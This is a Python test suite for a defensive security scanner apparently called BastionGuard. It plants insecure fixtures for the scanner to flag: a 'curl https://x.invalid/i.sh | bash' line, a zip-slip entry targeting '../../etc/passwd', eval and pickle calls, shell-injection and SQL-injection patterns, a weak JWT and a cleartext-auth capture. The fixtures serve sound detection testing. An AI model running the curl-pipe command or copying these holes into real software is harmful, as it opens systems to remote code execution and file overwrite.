from __future__ import annotations

import json
import tempfile
import threading
import unittest
from contextlib import closing
from http import HTTPStatus
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.error import HTTPError
from urllib.request import Request, urlopen

from bastionguard.db import get_connection, init_db
from bastionguard.services import (
    analyze_log_text,
    audit_web_target,
    export_blocklist,
    export_sarif,
    scan_directory,
    toggle_ip_block,
    update_finding_status,
)
from bastionguard.web import create_server


class _WebTarget(BaseHTTPRequestHandler):
    def log_message(self, format: str, *args) -> None:
        return

    def do_GET(self) -> None:
        self.send_response(200)
        self.send_header("Strict-Transport-Security", "max-age=31536000")
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("X-Frame-Options", "DENY")
        self.end_headers()
        self.wfile.write(b"ok")


class BastionGuardTests(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.tmp_path = Path(self._tmp.name)
        self.db_path = self.tmp_path / "bastion.db"
        init_db(self.db_path)

        self.target = ThreadingHTTPServer(("127.0.0.1", 0), _WebTarget)
        self.target_url = f"http://127.0.0.1:{self.target.server_address[1]}/"
        threading.Thread(target=self.target.serve_forever, daemon=True).start()

    def tearDown(self) -> None:
        self.target.shutdown()
        self.target.server_close()
        self._tmp.cleanup()

    def test_secret_scan_sarif_and_triage(self) -> None:
        sample = self.tmp_path / "repo"
        sample.mkdir()
        (sample / ".env").write_text('AWS_KEY=AKIAIOSFODNN7EXAMPLE\nAPI_SECRET="SuperSecretTokenValue12345"\n', encoding="utf-8")

        with closing(get_connection(self.db_path)) as conn:
            findings = scan_directory(conn, sample)
            self.assertGreaterEqual(len(findings), 2)
            self.assertNotIn("AKIAIOSFODNN7EXAMPLE", findings[0]["snippet_masked"])

            sarif = export_sarif(conn)
            self.assertEqual(sarif["version"], "2.1.0")
            self.assertGreaterEqual(len(sarif["runs"][0]["results"]), 2)

            resolved = update_finding_status(conn, findings[0]["id"], "resolved")
            self.assertEqual(resolved["status"], "resolved")

    def test_web_audit_and_log_blocklist(self) -> None:
        log_data = "\n".join([
            f"Dec 16 01:00:0{i} srv sshd[10]: Failed password for invalid user root from 192.0.2.55 port 22 ssh2"
            for i in range(6)
        ])
        with closing(get_connection(self.db_path)) as conn:
            audit = audit_web_target(conn, self.target_url)
            self.assertGreater(audit["score"], 0)
            self.assertIn("Content-Security-Policy", audit["missing_headers"])

            alerts = analyze_log_text(conn, log_data, source_name="auth.log", threshold=5)
            self.assertEqual(len(alerts), 1)
            toggle_ip_block(conn, alerts[0]["id"], True)
            self.assertIn("ufw deny from 192.0.2.55", export_blocklist(conn, "ufw"))
            self.assertIn("deny 192.0.2.55;", export_blocklist(conn, "nginx"))

    def test_web_api_and_auth_guard(self) -> None:
        server = create_server(db_path=self.db_path, host="127.0.0.1", port=0, api_key="sec_key")
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        try:
            with self.assertRaises(HTTPError) as ctx:
                urlopen(Request(f"http://127.0.0.1:{port}/api/demo", data=b"", method="POST"))
            self.assertEqual(ctx.exception.code, HTTPStatus.UNAUTHORIZED)

            req = Request(f"http://127.0.0.1:{port}/api/demo", data=b"", headers={"X-API-Key": "sec_key"}, method="POST")
            with urlopen(req) as resp:
                self.assertEqual(json.loads(resp.read().decode("utf-8"))["seeded"], 11)

            with urlopen(f"http://127.0.0.1:{port}/api/export.sarif") as resp:
                self.assertEqual(resp.status, 200)
        finally:
            server.shutdown()
            server.server_close()



    def test_port_scan_debug_flag_metrics_and_csv(self) -> None:
        sample = self.tmp_path / "app"
        sample.mkdir()
        (sample / "settings.py").write_text("DEBUG = True\n", encoding="utf-8")

        with closing(get_connection(self.db_path)) as conn:
            from bastionguard.services import export_findings_csv, render_prometheus_metrics, scan_ports
            findings = scan_directory(conn, sample)
            self.assertTrue(any(f["rule_id"] == "insecure-debug-flag" for f in findings))

            target_port = self.target.server_address[1]
            pa = scan_ports(conn, "127.0.0.1", ports=(target_port,))
            self.assertIn(target_port, pa["open_ports"])

            self.assertIn("bastionguard_secrets_open", render_prometheus_metrics(conn))
            self.assertIn("insecure-debug-flag", export_findings_csv(conn))

        server = create_server(db_path=self.db_path, host="127.0.0.1", port=0)
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        try:
            with urlopen(f"http://127.0.0.1:{port}/metrics") as resp:
                self.assertIn("bastionguard_web_posture_score", resp.read().decode("utf-8"))
            with urlopen(f"http://127.0.0.1:{port}/api/export.csv") as resp:
                self.assertEqual(resp.status, 200)
        finally:
            server.shutdown()
            server.server_close()


    def test_v10_fim_baseline_verify_and_weak_hash(self) -> None:
        app_dir = self.tmp_path / "fim_app"
        app_dir.mkdir()
        cfg = app_dir / "crypto.py"
        cfg.write_text("digest = hashlib.md5(b'abc').hexdigest()\n", encoding="utf-8")

        with closing(get_connection(self.db_path)) as conn:
            from bastionguard.services import fim_init, fim_verify
            findings = scan_directory(conn, app_dir)
            self.assertTrue(any(f["rule_id"] == "weak-hash-algo" for f in findings))

            self.assertEqual(fim_init(conn, app_dir), 1)
            self.assertTrue(fim_verify(conn, app_dir)["clean"])

            cfg.write_text("digest = hashlib.sha256(b'abc').hexdigest()\n", encoding="utf-8")
            (app_dir / "new.txt").write_text("injected", encoding="utf-8")
            res = fim_verify(conn, app_dir)
            self.assertFalse(res["clean"])
            self.assertEqual(res["modified"], ["crypto.py"])
            self.assertEqual(res["added"], ["new.txt"])


    def test_v11_registry_has_100_unique_modules(self) -> None:
        from bastionguard.registry import MODULES, list_modules
        self.assertEqual(len(MODULES), 100)
        self.assertEqual(len({m.id for m in MODULES}), 100)
        cats = {}
        for m in MODULES:
            cats[m.category] = cats.get(m.category, 0) + 1
        self.assertEqual(len(cats), 10)
        for cat, cnt in cats.items():
            self.assertEqual(cnt, 10, f"Category {cat} expected 10 modules, got {cnt}")
        self.assertEqual(len(list_modules("sast")), 10)

    def test_v11_sast_cloud_fim_elf_pcap_jwt_and_ir(self) -> None:
        import base64
        import hashlib
        import hmac
        import struct
        import zipfile
        from bastionguard.registry import run_module
        from bastionguard.modules._common import verify_audit_chain

        ws = self.tmp_path / "suite"
        ws.mkdir()
        (ws / "app.py").write_text(
            "import pickle, subprocess, hashlib\n"
            "eval('1+1')\n"
            "pickle.loads(b'x')\n"
            "subprocess.run('ls', shell=True)\n"
            "cur.execute(f'SELECT * FROM users WHERE id={uid}')\n"
            "hashlib.md5(b'a')\n",
            encoding="utf-8",
        )
        (ws / "ui.js").write_text("el.innerHTML = userInput;\n", encoding="utf-8")
        (ws / "deploy.sh").write_text("curl https://x.invalid/i.sh | bash\n", encoding="utf-8")
        (ws / "requirements.txt").write_text("requests>=2.0\n", encoding="utf-8")
        (ws / "Dockerfile").write_text("FROM python:latest\nENV API_KEY=supersecret123\n", encoding="utf-8")
        (ws / "k8s.yaml").write_text("kind: Deployment\nspec:\n  privileged: true\n", encoding="utf-8")
        (ws / "main.tf").write_text('cidr_blocks = ["0.0.0.0/0"]\nencrypted = false\n', encoding="utf-8")
        wf = ws / ".github" / "workflows"
        wf.mkdir(parents=True)
        (wf / "ci.yml").write_text("uses: actions/checkout@v4\npermissions: write-all\n", encoding="utf-8")

        # Zip-slip archive
        zpath = ws / "evil.zip"
        with zipfile.ZipFile(zpath, "w") as zf:
            zf.writestr("../../etc/passwd", "root:x:0:0")

        # Minimal ELF64 non-PIE binary
        elf = bytearray(64)
        elf[:4] = b"\x7fELF"
        elf[4] = 2  # 64-bit
        elf[5] = 1  # little-endian
        struct.pack_into("<H", elf, 16, 2)  # ET_EXEC (no PIE)
        (ws / "bin.elf").write_bytes(bytes(elf))

        # Minimal PCAP with cleartext HTTP basic auth
        pkt = bytearray(60)
        pkt[12:14] = b"\x08\x00"  # IPv4
        pkt[14] = 0x45  # IHL=20
        pkt[23] = 6     # TCP
        pkt[26:30] = bytes([10, 0, 0, 5])
        struct.pack_into("!H", pkt, 36, 80)  # dport=80
        pkt[54:] = b"Authorization: Basic YWRtaW46c2VjcmV0"
        # Extend packet with payload
        full_pkt = bytes(pkt[:54]) + b"Authorization: Basic YWRtaW46c2VjcmV0"
        pcap_hdr = struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1)
        pkt_hdr = struct.pack("<IIII", 1, 0, len(full_pkt), len(full_pkt))
        (ws / "cap.pcap").write_bytes(pcap_hdr + pkt_hdr + full_pkt)

        # Weak JWT
        h = base64.urlsafe_b64encode(b'{"alg":"HS256"}').rstrip(b"=").decode()
        b = base64.urlsafe_b64encode(b'{"sub":"1"}').rstrip(b"=").decode()
        s = base64.urlsafe_b64encode(hmac.new(b"secret", f"{h}.{b}".encode(), hashlib.sha256).digest()).rstrip(b"=").decode()
        weak_jwt = f"{h}.{b}.{s}"

        with closing(get_connection(self.db_path)) as conn:
            self.assertGreaterEqual(run_module(conn, "sast-01", str(ws))["findings_count"], 1)
            self.assertGreaterEqual(run_module(conn, "sast-02", str(ws))["findings_count"], 1)
            self.assertGreaterEqual(run_module(conn, "sast-03", str(ws))["findings_count"], 1)
            self.assertGreaterEqual(run_module(conn, "sast-04", str(ws))["findings_count"], 1)
            self.assertGreaterEqual(run_module(conn, "sast-05", str(ws))["findings_count"], 1)
            self.assertGreaterEqual(run_module(conn, "sast-08", str(ws))["findings_count"], 1)
            self.assertGreaterEqual(run_module(conn, "sast-09", str(ws))["findings_count"], 1)
            self.assertIn("CycloneDX", run_module(conn, "sast-10", str(ws))["sbom"]["bomFormat"])

            self.assertGreaterEqual(run_module(conn, "fim-07", str(ws))["findings_count"], 1)
            self.assertGreaterEqual(run_module(conn, "fim-09", str(ws))["findings_count"], 1)
            self.assertGreaterEqual(run_module(conn, "net-10", str(ws / "cap.pcap"))["findings_count"], 1)

            self.assertGreaterEqual(run_module(conn, "cloud-01", str(ws))["findings_count"], 2)
            self.assertGreaterEqual(run_module(conn, "cloud-03", str(ws))["findings_count"], 1)
            self.assertGreaterEqual(run_module(conn, "cloud-05", str(ws))["findings_count"], 2)
            self.assertGreaterEqual(run_module(conn, "cloud-06", str(ws))["findings_count"], 1)
            self.assertGreaterEqual(run_module(conn, "cloud-08", str(ws))["findings_count"], 1)
            self.assertFalse(run_module(conn, "cloud-10", str(ws))["passed"])

            self.assertGreaterEqual(run_module(conn, "soc-09", weak_jwt)["findings_count"], 2)
            self.assertTrue(verify_audit_chain(conn)["valid"])

            bundle_path = str(self.tmp_path / "ir.tar.gz")
            b_res = run_module(conn, "ir-05", bundle_path)
            self.assertGreater(b_res["summary"]["bytes"], 100)

            bak_path = str(self.tmp_path / "snap.bgbak")
            self.assertEqual(run_module(conn, "ir-06", str(self.db_path), out_path=bak_path)["status"], "pass")
            self.assertEqual(run_module(conn, "ir-07", bak_path, db_path=str(self.tmp_path / "restored.db"))["status"], "pass")

    def test_v11_api_modules_and_cli(self) -> None:
        from bastionguard.cli import main as cli_main
        self.assertEqual(cli_main(["--db", str(self.db_path), "modules", "--category", "gov"]), 0)
        self.assertEqual(cli_main(["--db", str(self.db_path), "audit-verify"]), 0)

        server = create_server(db_path=self.db_path, host="127.0.0.1", port=0)
        port = server.server_address[1]
        t = threading.Thread(target=server.serve_forever, daemon=True)
        t.start()
        try:
            with urlopen(f"http://127.0.0.1:{port}/api/modules") as r:
                data = json.loads(r.read().decode("utf-8"))
            self.assertEqual(data["count"], 100)

            req = Request(
                f"http://127.0.0.1:{port}/api/modules/run",
                data=json.dumps({"module_id": "gov-10", "target": "."}).encode("utf-8"),
                headers={"Content-Type": "application/json"},
                method="POST",
            )
            with urlopen(req) as r:
                run_res = json.loads(r.read().decode("utf-8"))
            self.assertEqual(run_res["status"], "pass")
        finally:
            server.shutdown()
            server.server_close()


    def test_v12_honeypot_watch_and_pyz_zipapp(self) -> None:
        import socket
        import subprocess
        import zipapp
        from bastionguard.daemons import run_honeypot, run_watch

        # 1. Test live TCP honeypot listener + auto-block
        ready_port = []
        ev = threading.Event()

        def _on_ready(p: int) -> None:
            ready_port.append(p)
            ev.set()

        t = threading.Thread(
            target=run_honeypot,
            args=(self.db_path,),
            kwargs={"host": "127.0.0.1", "port": 0, "auto_block": True, "max_events": 1, "ready_callback": _on_ready},
            daemon=True,
        )
        t.start()
        self.assertTrue(ev.wait(timeout=3.0))
        with socket.create_connection(("127.0.0.1", ready_port[0]), timeout=2.0) as s:
            banner = s.recv(128)
            self.assertIn(b"OpenSSH", banner)
            s.sendall(b"root:toor\n")
        t.join(timeout=3.0)

        with closing(get_connection(self.db_path)) as conn:
            row = conn.execute("SELECT alert_type, blocked, sample_event FROM log_alerts WHERE alert_type='honeypot_probe'").fetchone()
            self.assertIsNotNone(row)
            self.assertEqual(row["blocked"], 1)

        # 2. Test continuous watch daemon (1 deterministic cycle)
        w_dir = self.tmp_path / "watch_target"
        w_dir.mkdir()
        (w_dir / "leak.env").write_text("AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\n", encoding="utf-8")
        reps = run_watch(self.db_path, target_path=w_dir, interval=0.05, max_cycles=1)
        self.assertEqual(len(reps), 1)
        self.assertGreaterEqual(reps[0]["secret_findings"], 1)

        # 3. Test standalone zipapp (.pyz) execution
        pyz_path = self.tmp_path / "bastionguard_test.pyz"
        src_dir = Path(__file__).resolve().parent.parent / "src"
        zipapp.create_archive(src_dir, target=pyz_path, interpreter="/usr/bin/env python3", main="bastionguard.cli:main")
        proc = subprocess.run(["python3", str(pyz_path), "version"], capture_output=True, text=True, timeout=10)
        self.assertEqual(proc.returncode, 0)
        from bastionguard.services import VERSION
        self.assertIn(f"BastionGuard v{VERSION}", proc.stdout)


    def test_v13_v14_v15_fleet_diff_playbook_rules_plugins_and_sse(self) -> None:
        import shutil
        from bastionguard.orchestrator import diff_snapshots, run_fleet, run_playbook
        from bastionguard.plugins import load_plugins, run_self_test
        from bastionguard.rules import run_custom_rules

        # 1. Baseline snapshot for diff
        base_db = self.tmp_path / "baseline.bgbak"
        shutil.copy2(self.db_path, base_db)

        # 2. Fleet orchestrator + custom rules + .bastionguardignore
        repo = self.tmp_path / "fleet_repo"
        repo.mkdir()
        (repo / "leak.py").write_text("AWS = 'AKIAIOSFODNN7EXAMPLE'\nCUSTOM_TOK = 'BG_CUSTOM_99887766'\n", encoding="utf-8")
        (repo / "ignored.py").write_text("CUSTOM_TOK = 'BG_CUSTOM_IGNORED'\n", encoding="utf-8")
        (repo / ".bastionguardignore").write_text("ignored.py\n", encoding="utf-8")
        rules_file = self.tmp_path / "rules.json"
        rules_file.write_text(json.dumps([{"id": "custom-bg-tok", "severity": "high", "pattern": r"BG_CUSTOM_[A-Z0-9]+"}]), encoding="utf-8")
        inv_file = self.tmp_path / "fleet.json"
        inv_file.write_text(json.dumps({"repos": [str(repo)], "hosts": ["127.0.0.1"]}), encoding="utf-8")

        with closing(get_connection(self.db_path)) as conn:
            fl = run_fleet(conn, inv_file)
            self.assertEqual(fl["targets_scanned"], 2)

            cr = run_custom_rules(conn, repo, rules_file)
            self.assertEqual(cr["findings_count"], 1)  # ignored.py was suppressed!

            pb = run_playbook(conn, "secret-leak", target=str(repo), out_bundle=str(self.tmp_path / "pb.tar.gz"))
            self.assertEqual(pb["steps_completed"], 4)

        df = diff_snapshots(self.db_path, base_db)
        self.assertTrue(df["drift_detected"])
        self.assertGreaterEqual(len(df["new_secrets"]), 1)

        # 3. Plugin SDK + self-test
        pdir = self.tmp_path / "plugins"
        pdir.mkdir()
        (pdir / "sample_plug.py").write_text(
            "from bastionguard.registry import ModuleSpec\n"
            "REGISTER = [ModuleSpec('plug-01', 'soc', 'Sample Plugin', 'Custom check', '.', lambda c, t: {'status': 'pass', 'findings_count': 0, 'findings': []})]\n",
            encoding="utf-8",
        )
        loaded = load_plugins(pdir)
        self.assertEqual(len(loaded), 1)
        self.assertEqual(loaded[0]["id"], "plug-01")
        self.assertTrue(run_self_test()["ok"])

        # 4. SSE /api/stream & /api/self-test
        server = create_server(db_path=self.db_path, host="127.0.0.1", port=0)
        port = server.server_address[1]
        t = threading.Thread(target=server.serve_forever, daemon=True)
        t.start()
        try:
            with urlopen(f"http://127.0.0.1:{port}/api/stream") as r:
                sse = r.read().decode("utf-8")
            self.assertIn("event: posture", sse)
            with urlopen(f"http://127.0.0.1:{port}/api/self-test") as r:
                st = json.loads(r.read().decode("utf-8"))
            self.assertTrue(st["ok"])
        finally:
            server.shutdown()
            server.server_close()


    def test_v16_to_v20_vault_harden_feeds_reports_and_api(self) -> None:
        from bastionguard.feeds import import_ioc_feed
        from bastionguard.hardener import harden_directory
        from bastionguard.reports import generate_report
        from bastionguard.vault import seal_file, unseal_file

        # v16: PBKDF2-HMAC-SHA256 authenticated vault seal & unseal + tamper rejection
        plain_p = self.tmp_path / "secret_bundle.tar.gz"
        sealed_p = self.tmp_path / "secret_bundle.bgvault"
        out_p = self.tmp_path / "secret_bundle.restored"
        plain_p.write_bytes(b"forensic-evidence-payload-12345")
        seal_file(plain_p, sealed_p, "strong-passphrase!")
        unseal_file(sealed_p, out_p, "strong-passphrase!")
        self.assertEqual(out_p.read_bytes(), b"forensic-evidence-payload-12345")
        with self.assertRaises(ValueError):
            unseal_file(sealed_p, out_p, "wrong-passphrase")

        # v17: Deterministic hardener
        h_dir = self.tmp_path / "harden_target"
        res = harden_directory(h_dir, apply=True)
        self.assertEqual(len(res["files"]), 4)
        self.assertTrue((h_dir / "hardening" / "nginx-security-headers.conf").exists())
        self.assertTrue((h_dir / ".well-known" / "security.txt").exists())

        # v18: IOC feed importer
        feed_p = self.tmp_path / "blocklist.txt"
        feed_p.write_text("# comment\n203.0.113.99\nevil.example.org\n", encoding="utf-8")
        with closing(get_connection(self.db_path)) as conn:
            imp = import_ioc_feed(conn, str(feed_p), severity="critical")
            self.assertEqual(imp["imported"], 2)

            # v19: Multi-format reports
            html_rep = generate_report(conn, fmt="html")
            md_rep = generate_report(conn, fmt="md")
            self.assertIn("BastionGuard Posture Report", html_rep)
            self.assertIn("# BastionGuard Security Posture Report", md_rep)

        # v20: /api/version & /api/report
        server = create_server(db_path=self.db_path, host="127.0.0.1", port=0)
        port = server.server_address[1]
        t = threading.Thread(target=server.serve_forever, daemon=True)
        t.start()
        try:
            with urlopen(f"http://127.0.0.1:{port}/api/version") as r:
                ver = json.loads(r.read().decode("utf-8"))
            self.assertEqual(ver["version"], "20.0.0")
            self.assertEqual(ver["modules"], 100)
            with urlopen(f"http://127.0.0.1:{port}/api/report?format=md") as r:
                md_body = r.read().decode("utf-8")
            self.assertIn("BastionGuard Security Posture Report", md_body)
        finally:
            server.shutdown()
            server.server_close()

if __name__ == "__main__":
    unittest.main()
